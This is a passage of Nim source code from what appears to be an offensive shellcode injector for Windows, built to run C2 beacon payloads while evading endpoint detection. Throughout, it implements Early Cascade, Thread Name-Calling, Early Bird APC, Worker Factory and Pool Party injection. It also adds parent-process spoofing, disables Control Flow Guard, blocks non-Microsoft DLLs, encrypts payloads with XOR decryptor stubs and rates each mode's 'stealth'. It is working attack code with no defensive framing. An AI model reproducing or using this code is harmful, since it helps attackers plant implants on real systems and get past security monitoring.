      when defined(VERBOSE):
        echo "[*] Using Early Cascade injection (Shim Engine callback hijack)"
        echo "[*] Shellcode will execute BEFORE EDR DLLs load"

      var pi: PROCESS_INFORMATION

      # Early cascade MUST disable CFG in child process — the shim engine callback
      # dispatch goes through CFG validation which kills the process otherwise.
      # Always use extended startup info with MITIGATION_POLICY to disable CFG.
      block spawnCascadeTarget:
        const
          CASCADE_PROC_THREAD_ATTRIBUTE_MITIGATION_POLICY = 0x00020007'u
          PROCESS_CREATION_MITIGATION_POLICY_CONTROL_FLOW_GUARD_ALWAYS_OFF = 2'u64 shl 40

        # Count attributes: 1 for CFG disable, +1 for PPID, +1 for BNDM
        var attrCount = 1  # Always: CFG disable
        when USE_PPID_SPOOF: attrCount += 1
        when USE_BLOCK_NON_MS: attrCount += 1

        var attrSize: SIZE_T = 0
        discard InitializeProcThreadAttributeList(nil, cast[DWORD](attrCount), 0, addr attrSize)

        let attrListBuf = alloc(attrSize)
        let attrList = cast[LPPROC_THREAD_ATTRIBUTE_LIST](attrListBuf)

        if InitializeProcThreadAttributeList(attrList, cast[DWORD](attrCount), 0, addr attrSize) == 0:
          when defined(VERBOSE): echo &"[!] InitializeProcThreadAttributeList failed: {GetLastError()}"
          dealloc(attrListBuf)
          quit(1)

        # Mitigation policy: disable CFG (required) + optionally block non-MS DLLs
        var mitigationPolicy: uint64 = PROCESS_CREATION_MITIGATION_POLICY_CONTROL_FLOW_GUARD_ALWAYS_OFF
        when USE_BLOCK_NON_MS:
          const BNDM_POLICY = 1'u64 shl 44
          mitigationPolicy = mitigationPolicy or BNDM_POLICY
          when defined(VERBOSE): echo "[+] Block non-MS DLLs: enabled"

        discard UpdateProcThreadAttribute(
          attrList, cast[DWORD](0),
          cast[DWORD_PTR](CASCADE_PROC_THREAD_ATTRIBUTE_MITIGATION_POLICY),
          addr mitigationPolicy, sizeof(uint64).SIZE_T,
          nil, nil
        )
        when defined(VERBOSE): echo "[+] CFG disabled for child process (mitigation policy)"

        # PPID spoofing (optional)
        var hParent: HANDLE = 0
        when USE_PPID_SPOOF:
          const
            CASCADE_PROC_THREAD_ATTRIBUTE_PARENT_PROCESS = 0x00020000'u
            CASCADE_TH32CS_SNAPPROCESS = 0x00000002'u32
          let hSnapshot = CreateToolhelp32Snapshot(cast[DWORD](CASCADE_TH32CS_SNAPPROCESS), cast[DWORD](0))
          if hSnapshot != INVALID_HANDLE_VALUE:
            var pe32: PROCESSENTRY32
            pe32.dwSize = cast[DWORD](sizeof(PROCESSENTRY32))
            if Process32First(hSnapshot, addr pe32) != 0:
              while true:
                let exeName = cast[cstring](addr pe32.szExeFile[0])
                if $exeName == PPID_PARENT_NAME:
                  hParent = OpenProcess(PROCESS_CREATE_PROCESS, FALSE, pe32.th32ProcessID)
                  if hParent != 0:
                    discard UpdateProcThreadAttribute(
                      attrList, cast[DWORD](0),
                      cast[DWORD_PTR](CASCADE_PROC_THREAD_ATTRIBUTE_PARENT_PROCESS),
                      addr hParent, sizeof(HANDLE).SIZE_T,
                      nil, nil
                    )
                    when defined(VERBOSE): echo &"[+] PPID spoof: parent = {PPID_PARENT_NAME} (PID {pe32.th32ProcessID})"
                  break
                if Process32Next(hSnapshot, addr pe32) == 0:
                  break
            CloseHandle(hSnapshot)

        var si: STARTUPINFOEXA
        si.StartupInfo.cb = cast[DWORD](sizeof(STARTUPINFOEXA))
        si.lpAttributeList = attrList

        var cmdLine = newString(SPAWN_PROCESS_PATH.len + 1)
        cmdLine[0 ..< SPAWN_PROCESS_PATH.len] = SPAWN_PROCESS_PATH
        cmdLine[SPAWN_PROCESS_PATH.len] = '\0'

        if CreateProcessA(
          nil,
          cast[LPSTR](addr cmdLine[0]),
          nil,
          nil,
          FALSE,
          CREATE_SUSPENDED or EXTENDED_STARTUPINFO_PRESENT,
          nil,
          nil,
          cast[LPSTARTUPINFOA](addr si),
          addr pi
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] CreateProcess failed: {GetLastError()}"
          dealloc(attrListBuf)
          quit(1)

        DeleteProcThreadAttributeList(attrList)
        dealloc(attrListBuf)
        if hParent != 0: CloseHandle(hParent)

      when defined(VERBOSE):
        echo &"[+] Spawned process PID: {pi.dwProcessId} (CFG disabled)"

      # Handle Caro-Kann inline if enabled (encrypt shellcode, build decryptor)
      when USE_CARO_INLINE:
        when defined(VERBOSE):
          echo "[*] Building Caro-Kann inline decryptor for cascade payload..."

        randomize()
        let caroXorKey = cast[uint32](rand(high(int)))
        let encPayload = xor32EncryptPayload(shellcode, caroXorKey)
        var decryptorStub = buildCaroInlineStub(encPayload, caroXorKey, cast[uint32](CARO_SLEEP_MS))

        when defined(VERBOSE):
          echo &"[+] Caro-Kann inline stub: {decryptorStub.len} bytes (payload encrypted with XOR32 key: {caroXorKey:#x})"

        if not cascadeInject(pi.hProcess, pi.hThread, decryptorStub):
          when defined(VERBOSE):
            echo "[!] Early Cascade injection failed"
          quit(1)
      else:
        if not cascadeInject(pi.hProcess, pi.hThread, shellcode):
          when defined(VERBOSE):
            echo "[!] Early Cascade injection failed"
          quit(1)

      when defined(VERBOSE):
        echo "[+] Early Cascade injection complete"

      CloseHandle(pi.hProcess)
      CloseHandle(pi.hThread)
      quit(0)

    elif USE_THREAD_NAME_CALLING:
      # === THREAD NAME-CALLING INJECTION (thread naming write primitive) ===
      when SPAWN_PROCESS_PATH == "":
        {.fatal: "Thread Name-Calling requires --spawn-process".}

      when defined(VERBOSE):
        echo "[*] Using Thread Name-Calling injection (two-APC approach)"
        echo "[*] No VirtualAllocEx or WriteProcessMemory — GetThreadDescription allocates remote heap"

      var pi: PROCESS_INFORMATION

      # Spawn suspended process with optional PPID spoofing + BNDM
      block spawnTncTarget:
        when USE_PPID_SPOOF or USE_BLOCK_NON_MS:
          var attrCount = 0
          when USE_PPID_SPOOF: attrCount += 1
          when USE_BLOCK_NON_MS: attrCount += 1

          var attrSize: SIZE_T = 0
          discard InitializeProcThreadAttributeList(nil, cast[DWORD](attrCount), 0, addr attrSize)

          let attrListBuf = alloc(attrSize)
          let attrList = cast[LPPROC_THREAD_ATTRIBUTE_LIST](attrListBuf)

          if InitializeProcThreadAttributeList(attrList, cast[DWORD](attrCount), 0, addr attrSize) == 0:
            when defined(VERBOSE): echo &"[!] InitializeProcThreadAttributeList failed: {GetLastError()}"
            dealloc(attrListBuf)
            quit(1)

          when USE_BLOCK_NON_MS:
            const
              TNC_PROC_THREAD_ATTRIBUTE_MITIGATION_POLICY = 0x00020007'u
              TNC_BNDM_POLICY = 1'u64 shl 44
            var mitigationPolicy: uint64 = TNC_BNDM_POLICY
            discard UpdateProcThreadAttribute(
              attrList, cast[DWORD](0),
              cast[DWORD_PTR](TNC_PROC_THREAD_ATTRIBUTE_MITIGATION_POLICY),
              addr mitigationPolicy, sizeof(uint64).SIZE_T,
              nil, nil
            )
            when defined(VERBOSE): echo "[+] Block non-MS DLLs: enabled"

          var hParent: HANDLE = 0
          when USE_PPID_SPOOF:
            const
              TNC_PROC_THREAD_ATTRIBUTE_PARENT_PROCESS = 0x00020000'u
              TNC_TH32CS_SNAPPROCESS = 0x00000002'u32
            let hSnapshot = CreateToolhelp32Snapshot(cast[DWORD](TNC_TH32CS_SNAPPROCESS), cast[DWORD](0))
            if hSnapshot != INVALID_HANDLE_VALUE:
              var pe32: PROCESSENTRY32
              pe32.dwSize = cast[DWORD](sizeof(PROCESSENTRY32))
              if Process32First(hSnapshot, addr pe32) != 0:
                while true:
                  let exeName = cast[cstring](addr pe32.szExeFile[0])
                  if $exeName == PPID_PARENT_NAME:
                    hParent = OpenProcess(PROCESS_CREATE_PROCESS, FALSE, pe32.th32ProcessID)
                    if hParent != 0:
                      discard UpdateProcThreadAttribute(
                        attrList, cast[DWORD](0),
                        cast[DWORD_PTR](TNC_PROC_THREAD_ATTRIBUTE_PARENT_PROCESS),
                        addr hParent, sizeof(HANDLE).SIZE_T,
                        nil, nil
                      )
                      when defined(VERBOSE): echo &"[+] PPID spoof: parent = {PPID_PARENT_NAME} (PID {pe32.th32ProcessID})"
                    break
                  if Process32Next(hSnapshot, addr pe32) == 0:
                    break
              CloseHandle(hSnapshot)

          var si: STARTUPINFOEXA
          si.StartupInfo.cb = cast[DWORD](sizeof(STARTUPINFOEXA))
          si.lpAttributeList = attrList

          var cmdLine = newString(SPAWN_PROCESS_PATH.len + 1)
          cmdLine[0 ..< SPAWN_PROCESS_PATH.len] = SPAWN_PROCESS_PATH
          cmdLine[SPAWN_PROCESS_PATH.len] = '\0'

          if CreateProcessA(
            nil,
            cast[LPSTR](addr cmdLine[0]),
            nil, nil, FALSE,
            CREATE_SUSPENDED or EXTENDED_STARTUPINFO_PRESENT,
            nil, nil,
            cast[LPSTARTUPINFOA](addr si),
            addr pi
          ) == 0:
            when defined(VERBOSE):
              echo &"[!] CreateProcess failed: {GetLastError()}"
            dealloc(attrListBuf)
            quit(1)

          DeleteProcThreadAttributeList(attrList)
          dealloc(attrListBuf)
          if hParent != 0: CloseHandle(hParent)

        else:
          # Simple spawn without PPID/BNDM
          var si: STARTUPINFOA
          si.cb = cast[DWORD](sizeof(STARTUPINFOA))

          var cmdLine = newString(SPAWN_PROCESS_PATH.len + 1)
          cmdLine[0 ..< SPAWN_PROCESS_PATH.len] = SPAWN_PROCESS_PATH
          cmdLine[SPAWN_PROCESS_PATH.len] = '\0'

          if CreateProcessA(
            nil,
            cast[LPSTR](addr cmdLine[0]),
            nil, nil, FALSE,
            CREATE_SUSPENDED,
            nil, nil,
            addr si,
            addr pi
          ) == 0:
            when defined(VERBOSE):
              echo &"[!] CreateProcess failed: {GetLastError()}"
            quit(1)

      when defined(VERBOSE):
        echo &"[+] Spawned process PID: {pi.dwProcessId}"

      # Handle Caro-Kann inline if enabled (encrypt shellcode, build decryptor)
      when USE_CARO_INLINE:
        when defined(VERBOSE):
          echo "[*] Building Caro-Kann inline decryptor for Thread Name-Calling payload..."

        randomize()
        let caroXorKey = cast[uint32](rand(high(int)))
        let encPayload = xor32EncryptPayload(shellcode, caroXorKey)
        var decryptorStub = buildCaroInlineStub(encPayload, caroXorKey, cast[uint32](CARO_SLEEP_MS))

        when defined(VERBOSE):
          echo &"[+] Caro-Kann inline stub: {decryptorStub.len} bytes (payload encrypted with XOR32 key: {caroXorKey:#x})"

        if not threadNameCallingInject(pi.hProcess, pi.hThread, decryptorStub):
          when defined(VERBOSE):
            echo "[!] Thread Name-Calling injection failed"
          quit(1)
      else:
        if not threadNameCallingInject(pi.hProcess, pi.hThread, shellcode):
          when defined(VERBOSE):
            echo "[!] Thread Name-Calling injection failed"
          quit(1)

      when defined(VERBOSE):
        echo "[+] Thread Name-Calling injection complete"

      CloseHandle(pi.hProcess)
      CloseHandle(pi.hThread)
      quit(0)

    elif USE_EARLY_BIRD:
      # === EARLY BIRD APC INJECTION (pre-EDR APC queue on suspended thread) ===
      when SPAWN_PROCESS_PATH == "":
        {.fatal: "Early Bird requires --spawn-process".}

      when defined(VERBOSE):
        echo "[*] Using Early Bird APC injection"
        echo "[*] APC fires inside LdrpInitialize → NtTestAlert, before EDR hooks install"

      var pi: PROCESS_INFORMATION

      # Spawn suspended process with optional PPID spoofing + BNDM
      block spawnEarlyBirdTarget:
        when USE_PPID_SPOOF or USE_BLOCK_NON_MS:
          var attrCount = 0
          when USE_PPID_SPOOF: attrCount += 1
          when USE_BLOCK_NON_MS: attrCount += 1

          var attrSize: SIZE_T = 0
          discard InitializeProcThreadAttributeList(nil, cast[DWORD](attrCount), 0, addr attrSize)

          let attrListBuf = alloc(attrSize)
          let attrList = cast[LPPROC_THREAD_ATTRIBUTE_LIST](attrListBuf)

          if InitializeProcThreadAttributeList(attrList, cast[DWORD](attrCount), 0, addr attrSize) == 0:
            when defined(VERBOSE): echo &"[!] InitializeProcThreadAttributeList failed: {GetLastError()}"
            dealloc(attrListBuf)
            quit(1)

          when USE_BLOCK_NON_MS:
            const
              EB_PROC_THREAD_ATTRIBUTE_MITIGATION_POLICY = 0x00020007'u
              EB_BNDM_POLICY = 1'u64 shl 44
            var mitigationPolicy: uint64 = EB_BNDM_POLICY
            discard UpdateProcThreadAttribute(
              attrList, cast[DWORD](0),
              cast[DWORD_PTR](EB_PROC_THREAD_ATTRIBUTE_MITIGATION_POLICY),
              addr mitigationPolicy, sizeof(uint64).SIZE_T,
              nil, nil
            )
            when defined(VERBOSE): echo "[+] Block non-MS DLLs: enabled"

          var hParent: HANDLE = 0
          when USE_PPID_SPOOF:
            const
              EB_PROC_THREAD_ATTRIBUTE_PARENT_PROCESS = 0x00020000'u
              EB_TH32CS_SNAPPROCESS = 0x00000002'u32
            let hSnapshot = CreateToolhelp32Snapshot(cast[DWORD](EB_TH32CS_SNAPPROCESS), cast[DWORD](0))
            if hSnapshot != INVALID_HANDLE_VALUE:
              var pe32: PROCESSENTRY32
              pe32.dwSize = cast[DWORD](sizeof(PROCESSENTRY32))
              if Process32First(hSnapshot, addr pe32) != 0:
                while true:
                  let exeName = cast[cstring](addr pe32.szExeFile[0])
                  if $exeName == PPID_PARENT_NAME:
                    hParent = OpenProcess(PROCESS_CREATE_PROCESS, FALSE, pe32.th32ProcessID)
                    if hParent != 0:
                      discard UpdateProcThreadAttribute(
                        attrList, cast[DWORD](0),
                        cast[DWORD_PTR](EB_PROC_THREAD_ATTRIBUTE_PARENT_PROCESS),
                        addr hParent, sizeof(HANDLE).SIZE_T,
                        nil, nil
                      )
                      when defined(VERBOSE): echo &"[+] PPID spoof: parent = {PPID_PARENT_NAME} (PID {pe32.th32ProcessID})"
                    break
                  if Process32Next(hSnapshot, addr pe32) == 0:
                    break
              CloseHandle(hSnapshot)

          var si: STARTUPINFOEXA
          si.StartupInfo.cb = cast[DWORD](sizeof(STARTUPINFOEXA))
          si.lpAttributeList = attrList

          var cmdLine = newString(SPAWN_PROCESS_PATH.len + 1)
          cmdLine[0 ..< SPAWN_PROCESS_PATH.len] = SPAWN_PROCESS_PATH
          cmdLine[SPAWN_PROCESS_PATH.len] = '\0'

          if CreateProcessA(
            nil,
            cast[LPSTR](addr cmdLine[0]),
            nil, nil, FALSE,
            CREATE_SUSPENDED or EXTENDED_STARTUPINFO_PRESENT,
            nil, nil,
            cast[LPSTARTUPINFOA](addr si),
            addr pi
          ) == 0:
            when defined(VERBOSE):
              echo &"[!] CreateProcess failed: {GetLastError()}"
            dealloc(attrListBuf)
            quit(1)

          DeleteProcThreadAttributeList(attrList)
          dealloc(attrListBuf)
          if hParent != 0: CloseHandle(hParent)

        else:
          # Simple spawn without PPID/BNDM
          var si: STARTUPINFOA
          si.cb = cast[DWORD](sizeof(STARTUPINFOA))

          var cmdLine = newString(SPAWN_PROCESS_PATH.len + 1)
          cmdLine[0 ..< SPAWN_PROCESS_PATH.len] = SPAWN_PROCESS_PATH
          cmdLine[SPAWN_PROCESS_PATH.len] = '\0'

          if CreateProcessA(
            nil,
            cast[LPSTR](addr cmdLine[0]),
            nil, nil, FALSE,
            CREATE_SUSPENDED,
            nil, nil,
            addr si,
            addr pi
          ) == 0:
            when defined(VERBOSE):
              echo &"[!] CreateProcess failed: {GetLastError()}"
            quit(1)

      when defined(VERBOSE):
        echo &"[+] Spawned process PID: {pi.dwProcessId}"

      when USE_CARO_KANN:
        when defined(VERBOSE):
          echo "[*] Early Bird + Caro-Kann (egg-patched static decryptor stub)"
          echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"

        if not earlyBirdInjectCaro(pi.hProcess, pi.hThread, shellcode, cast[uint32](CARO_SLEEP_MS)):
          when defined(VERBOSE):
            echo "[!] Early Bird + Caro-Kann injection failed"
          TerminateProcess(pi.hProcess, 1)
          CloseHandle(pi.hThread)
          CloseHandle(pi.hProcess)
          quit(1)
      else:
        if not earlyBirdInject(pi.hProcess, pi.hThread, shellcode):
          when defined(VERBOSE):
            echo "[!] Early Bird injection failed"
          TerminateProcess(pi.hProcess, 1)
          CloseHandle(pi.hThread)
          CloseHandle(pi.hProcess)
          quit(1)

      when defined(VERBOSE):
        echo "[+] Early Bird injection complete"

      CloseHandle(pi.hThread)
      CloseHandle(pi.hProcess)
      quit(0)

    else:
      # === NORMAL MODE ===

      # Check if remote injection is requested
      when SPAWN_PROCESS_PATH != "" or INJECT_PROCESS_NAME != "":
        # === WORKER FACTORY INJECTION (9.7/10 stealth) ===
        when USE_WORKER_FACTORY and USE_CARO_KANN and USE_RWX_HUNT:
          # === WORKER FACTORY + CARO-KANN + RWX HUNTER (ULTIMATE 9.5/10 STEALTH) ===
          when defined(VERBOSE):
            echo "[*] Mode: Worker Factory + Caro-Kann + RWX Hunter (ULTIMATE 9.5/10)"

          when INJECT_PROCESS_NAME == "":
            {.fatal: "Worker Factory requires --inject-process <process_name>".}

          # Step 1: Hunt for existing RWX memory
          # Need space for encrypted shellcode + ~128-byte Caro-Kann stub + padding
          let minSize = shellcode.len.SIZE_T + 512
          let (hProcess, rwxAddr, rwxSize) = huntRwxTarget(INJECT_PROCESS_NAME, minSize)

          if hProcess == 0 or rwxAddr == nil:
            when defined(VERBOSE):
              echo &"[!] No RWX memory found in {INJECT_PROCESS_NAME}"
            quit(1)

          when defined(VERBOSE):
            echo &"[+] Found RWX: 0x{cast[uint64](rwxAddr).toHex()} (size: {rwxSize} bytes)"

          # Generate XOR key
          randomize()
          let xorKey = cast[uint32](rand(high(int)))

          # Encrypt shellcode
          let encryptedShellcode = xorEncryptWorkerFactory(shellcode, xorKey)

          # Build stub
          var stub = buildWorkerFactoryCaroKannStub(encryptedShellcode, xorKey,
                                                    cast[uint32](CARO_SLEEP_MS))

          # Calculate addresses
          let encryptedAddr = rwxAddr
          let stubAddr = cast[PVOID](cast[uint64](rwxAddr) + encryptedShellcode.len.uint64)

          # Patch EGGs
          if not patchWorkerFactoryStubEggs(stub, stubAddr, encryptedAddr):
            when defined(VERBOSE):
              echo "[!] Failed to patch stub"
            quit(1)

          # Write encrypted shellcode to existing RWX
          var ultimateBytesWritten: SIZE_T
          if WriteProcessMemory(hProcess, encryptedAddr, unsafeAddr encryptedShellcode[0],
                               encryptedShellcode.len.SIZE_T, addr ultimateBytesWritten) == 0:
            when defined(VERBOSE):
              echo "[!] WriteProcessMemory failed (shellcode)"
            quit(1)

          # Write stub after shellcode
          if WriteProcessMemory(hProcess, stubAddr, addr stub[0],
                               stub.len.SIZE_T, addr ultimateBytesWritten) == 0:
            when defined(VERBOSE):
              echo "[!] WriteProcessMemory failed (stub)"
            quit(1)

          # Find WorkerFactory handle
          let hWorkerFactory = findWorkerFactoryHandle(hProcess)
          if hWorkerFactory == 0:
            when defined(VERBOSE):
              echo "[!] No WorkerFactory handle found"
            quit(1)

          # Inject via TP_WORK (callback points to stub in existing RWX!)
          if not workerFactoryInject(hProcess, hWorkerFactory, shellcode, stubAddr):
            when defined(VERBOSE):
              echo "[!] Worker Factory injection failed"
            quit(1)

          when defined(VERBOSE):
            echo "[+] ULTIMATE COMBO injection successful"

          CloseHandle(hProcess)
          quit(0)

          # Unreachable dummy declarations for compiler
          var pi: PROCESS_INFORMATION
          var targetHandle: HANDLE

        elif USE_WORKER_FACTORY and USE_CARO_KANN:
          # === WORKER FACTORY + CARO-KANN (9.2/10 STEALTH) ===
          when defined(VERBOSE):
            echo "[*] Mode: Worker Factory + Caro-Kann"

          when INJECT_PROCESS_NAME == "":
            {.fatal: "Worker Factory requires --inject-process <process_name>".}

          # Find target process
          let wfSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
          if wfSnapshot == INVALID_HANDLE_VALUE:
            when defined(VERBOSE):
              echo "[!] CreateToolhelp32Snapshot failed"
            quit(1)

          var wfPE32: PROCESSENTRY32
          wfPE32.dwSize = cast[DWORD](sizeof(PROCESSENTRY32))

          var wfPID: DWORD = 0
          if Process32First(wfSnapshot, addr wfPE32) != 0:
            while true:
              let procName = ($cast[cstring](addr wfPE32.szExeFile)).toLowerAscii()
              if procName == INJECT_PROCESS_NAME.toLowerAscii():
                wfPID = wfPE32.th32ProcessID
                when defined(VERBOSE):
                  echo &"[+] Found target: {INJECT_PROCESS_NAME} (PID: {wfPID})"
                break
              if Process32Next(wfSnapshot, addr wfPE32) == 0:
                break

          CloseHandle(wfSnapshot)

          if wfPID == 0:
            when defined(VERBOSE):
              echo &"[!] Process not found: {INJECT_PROCESS_NAME}"
            quit(1)

          # Open process
          let hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, wfPID)
          if hProcess == 0:
            when defined(VERBOSE):
              echo "[!] OpenProcess failed"
            quit(1)

          # Find WorkerFactory handle
          let hWorkerFactory = findWorkerFactoryHandle(hProcess)
          if hWorkerFactory == 0:
            when defined(VERBOSE):
              echo "[!] No WorkerFactory handle found"
            CloseHandle(hProcess)
            quit(1)

          when defined(VERBOSE):
            echo &"[+] Found WorkerFactory handle: 0x{cast[uint64](hWorkerFactory).toHex()}"

          # Generate random XOR key
          randomize()
          let xorKey = cast[uint32](rand(high(int)))

          # Call Worker Factory + Caro-Kann
          if not workerFactoryCaroKannRemote(hProcess, hWorkerFactory, shellcode,
                                             xorKey, cast[uint32](CARO_SLEEP_MS)):
            when defined(VERBOSE):
              echo "[!] Worker Factory + Caro-Kann injection failed"
            CloseHandle(hProcess)
            quit(1)

          when defined(VERBOSE):
            echo &"[+] Injection successful - beacon should connect after {CARO_SLEEP_MS}ms"

          CloseHandle(hProcess)
          quit(0)

          # Unreachable dummy declarations for compiler
          var pi: PROCESS_INFORMATION
          var targetHandle: HANDLE

        elif USE_WORKER_FACTORY and USE_CARO_INLINE:
          # === WORKER FACTORY + CARO-XOR2 (9.2/10 STEALTH) ===
          when defined(VERBOSE):
            echo "[*] Mode: Worker Factory + Caro-Kann Inline (polymorphic)"

          when INJECT_PROCESS_NAME == "":
            {.fatal: "Worker Factory requires --inject-process <process_name>".}

          # Find target process
          let wfSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
          if wfSnapshot == INVALID_HANDLE_VALUE:
            when defined(VERBOSE):
              echo "[!] CreateToolhelp32Snapshot failed"
            quit(1)

          var wfPE32: PROCESSENTRY32
          wfPE32.dwSize = cast[DWORD](sizeof(PROCESSENTRY32))

          var wfPID: DWORD = 0
          if Process32First(wfSnapshot, addr wfPE32) != 0:
            while true:
              let procName = ($cast[cstring](addr wfPE32.szExeFile)).toLowerAscii()
              if procName == INJECT_PROCESS_NAME.toLowerAscii():
                wfPID = wfPE32.th32ProcessID
                when defined(VERBOSE):
                  echo &"[+] Found target: {INJECT_PROCESS_NAME} (PID: {wfPID})"
                break
              if Process32Next(wfSnapshot, addr wfPE32) == 0:
                break

          CloseHandle(wfSnapshot)

          if wfPID == 0:
            when defined(VERBOSE):
              echo &"[!] Process not found: {INJECT_PROCESS_NAME}"
            quit(1)

          # Open process
          let hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, wfPID)
          if hProcess == 0:
            when defined(VERBOSE):
              echo "[!] OpenProcess failed"
            quit(1)

          # Find WorkerFactory handle
          let hWorkerFactory = findWorkerFactoryHandle(hProcess)
          if hWorkerFactory == 0:
            when defined(VERBOSE):
              echo "[!] No WorkerFactory handle found"
            CloseHandle(hProcess)
            quit(1)

          when defined(VERBOSE):
            echo &"[+] Found WorkerFactory handle: 0x{cast[uint64](hWorkerFactory).toHex()}"

          # Generate random XOR key
          randomize()
          let xorKey = cast[uint32](rand(high(int)))

          # Call Worker Factory + Caro-XOR2
          if not workerFactoryCaroKannXor2Remote(hProcess, hWorkerFactory, shellcode,
                                                 xorKey, cast[uint32](CARO_SLEEP_MS)):
            when defined(VERBOSE):
              echo "[!] Worker Factory + Caro-Kann Inline (polymorphic) injection failed"
            CloseHandle(hProcess)
            quit(1)

          when defined(VERBOSE):
            echo &"[+] Injection successful - beacon should connect after {CARO_SLEEP_MS}ms"

          CloseHandle(hProcess)
          quit(0)

          # Unreachable dummy declarations for compiler
          var pi: PROCESS_INFORMATION
          var targetHandle: HANDLE

        elif USE_WORKER_FACTORY and USE_RWX_HUNT:
          # === WORKER FACTORY + RWX HUNTER (9.2/10 STEALTH) ===
          when defined(VERBOSE):
            echo "[*] === WORKER FACTORY + RWX HUNTER (9.2/10 STEALTH) ==="
            echo &"[*] Target process: {INJECT_PROCESS_NAME}"

          when INJECT_PROCESS_NAME == "":
            {.fatal: "Worker Factory requires --inject-process <process_name>".}

          # Find target process
          let wfSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
          if wfSnapshot == INVALID_HANDLE_VALUE:
            quit(1)

          var wfPE32: PROCESSENTRY32
          wfPE32.dwSize = cast[DWORD](sizeof(PROCESSENTRY32))

          var wfPID: DWORD = 0
          if Process32First(wfSnapshot, addr wfPE32) != 0:
            while true:
              let procName = ($cast[cstring](addr wfPE32.szExeFile)).toLowerAscii()
              if procName == INJECT_PROCESS_NAME.toLowerAscii():
                wfPID = wfPE32.th32ProcessID
                break
              if Process32Next(wfSnapshot, addr wfPE32) == 0:
                break

          CloseHandle(wfSnapshot)

          if wfPID == 0:
            quit(1)

          # Call Worker Factory + RWX Hunter
          if not workerFactoryRWXHunter(shellcode, wfPID):
            quit(1)

          quit(0)

          # Unreachable dummy declarations for compiler
          var pi: PROCESS_INFORMATION
          var targetHandle: HANDLE

        elif USE_WORKER_FACTORY:
          # === WORKER FACTORY (9/10 STEALTH) ===
          when defined(VERBOSE):
            echo "[*] === WORKER FACTORY (9/10 STEALTH) ==="
            echo &"[*] Target process: {INJECT_PROCESS_NAME}"

          when INJECT_PROCESS_NAME == "":
            {.fatal: "Worker Factory requires --inject-process <process_name>".}

          # Find target process
          let wfSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
          if wfSnapshot == INVALID_HANDLE_VALUE:
            quit(1)

          var wfPE32: PROCESSENTRY32
          wfPE32.dwSize = cast[DWORD](sizeof(PROCESSENTRY32))

          var wfPID: DWORD = 0
          if Process32First(wfSnapshot, addr wfPE32) != 0:
            while true:
              let procName = ($cast[cstring](addr wfPE32.szExeFile)).toLowerAscii()
              if procName == INJECT_PROCESS_NAME.toLowerAscii():
                wfPID = wfPE32.th32ProcessID
                break
              if Process32Next(wfSnapshot, addr wfPE32) == 0:
                break

          CloseHandle(wfSnapshot)

          if wfPID == 0:
            quit(1)

          # Optionally wrap shellcode with CoE wrapper if --coe-wrapper flag enabled
          when USE_COE_WRAPPER:
            when defined(VERBOSE):
              echo "[*] CoE wrapper enabled - wrapping shellcode"

            var wfCoeBytes: seq[byte] = @[
              0xE8'u8, 0x02'u8, 0x00'u8, 0x00'u8, 0x00'u8,  # call +2
              0xEB'u8, 0xFE'u8                               # jmp $ (infinite loop)
            ]
            let wfWrappedShellcode = wfCoeBytes & shellcode

            when defined(VERBOSE):
              echo &"[*] Wrapped shellcode with 7-byte CoE stub: {wfWrappedShellcode.len} bytes total"

            if not workerFactoryRemote(wfWrappedShellcode, wfPID):
              quit(1)
          else:
            when defined(VERBOSE):
              echo "[*] CoE wrapper disabled - using raw shellcode"

            if not workerFactoryRemote(shellcode, wfPID):
              quit(1)

          quit(0)

          # Unreachable dummy declarations for compiler
          var pi: PROCESS_INFORMATION
          var targetHandle: HANDLE

        # === POOL PARTY TP_WAIT + CARO-XOR2 INJECTION (9/10 stealth) ===
        elif USE_POOL_PARTY_WAIT and USE_CARO_INLINE:
          when defined(debugPoolParty):
            echo "[*] === POOL PARTY TP_WAIT + CARO-XOR2 INJECTION MODE ==="
            echo &"[*] Target process: {INJECT_PROCESS_NAME}"
            echo &"[*] Caro-Kann Inline (polymorphic) sleep: {CARO_SLEEP_MS}ms"
            echo "[*] Two-stage memory: RW encrypted + RX inline stub"

          # Pool Party REQUIRES inject-process
          when INJECT_PROCESS_NAME == "":
            {.fatal: "Pool Party requires --inject-process <process_name>".}

          # Find target process by name
          let poolPartySnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
          if poolPartySnapshot == INVALID_HANDLE_VALUE:
            when defined(debugPoolParty):
              echo &"[!] CreateToolhelp32Snapshot failed: {GetLastError()}"
            quit(1)

          var poolPartyPE32: PROCESSENTRY32
          poolPartyPE32.dwSize = cast[DWORD](sizeof(PROCESSENTRY32))

          var poolPartyPID: DWORD = 0
          if Process32First(poolPartySnapshot, addr poolPartyPE32) != 0:
            while true:
              let procName = ($cast[cstring](addr poolPartyPE32.szExeFile)).toLowerAscii()
              if procName == INJECT_PROCESS_NAME.toLowerAscii():
                poolPartyPID = poolPartyPE32.th32ProcessID
                when defined(debugPoolParty):
                  echo &"[+] Found process: {procName} (PID: {poolPartyPID})"
                break
              if Process32Next(poolPartySnapshot, addr poolPartyPE32) == 0:
                break

          CloseHandle(poolPartySnapshot)

          if poolPartyPID == 0:
            when defined(debugPoolParty):
              echo &"[!] Failed to find process: {INJECT_PROCESS_NAME}"
            quit(1)

          # Open process with full access
          let hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, poolPartyPID)
          if hProcess == 0:
            when defined(debugPoolParty):
              echo &"[!] OpenProcess failed: {GetLastError()}"
            quit(1)

          when defined(debugPoolParty):
            echo &"[+] Opened process handle: 0x{hProcess.toHex()}"

          # Generate random XOR key
          let xorKey = cast[uint32](rand(high(int)))

          # Call Pool Party + Caro-XOR2 injection
          if not poolPartyCaroKannXor2Remote(hProcess, shellcode, xorKey, cast[uint32](CARO_SLEEP_MS)):
            when defined(debugPoolParty):
              echo "[!] Pool Party + Caro-XOR2 injection failed"
            quit(1)

          when defined(debugPoolParty):
            echo "[+] Pool Party + Caro-XOR2 injection completed successfully"

          quit(0)  # EXIT - do not fall through to other injection methods

          # Unreachable dummy declarations for compiler
          var pi: PROCESS_INFORMATION
          var targetHandle: HANDLE

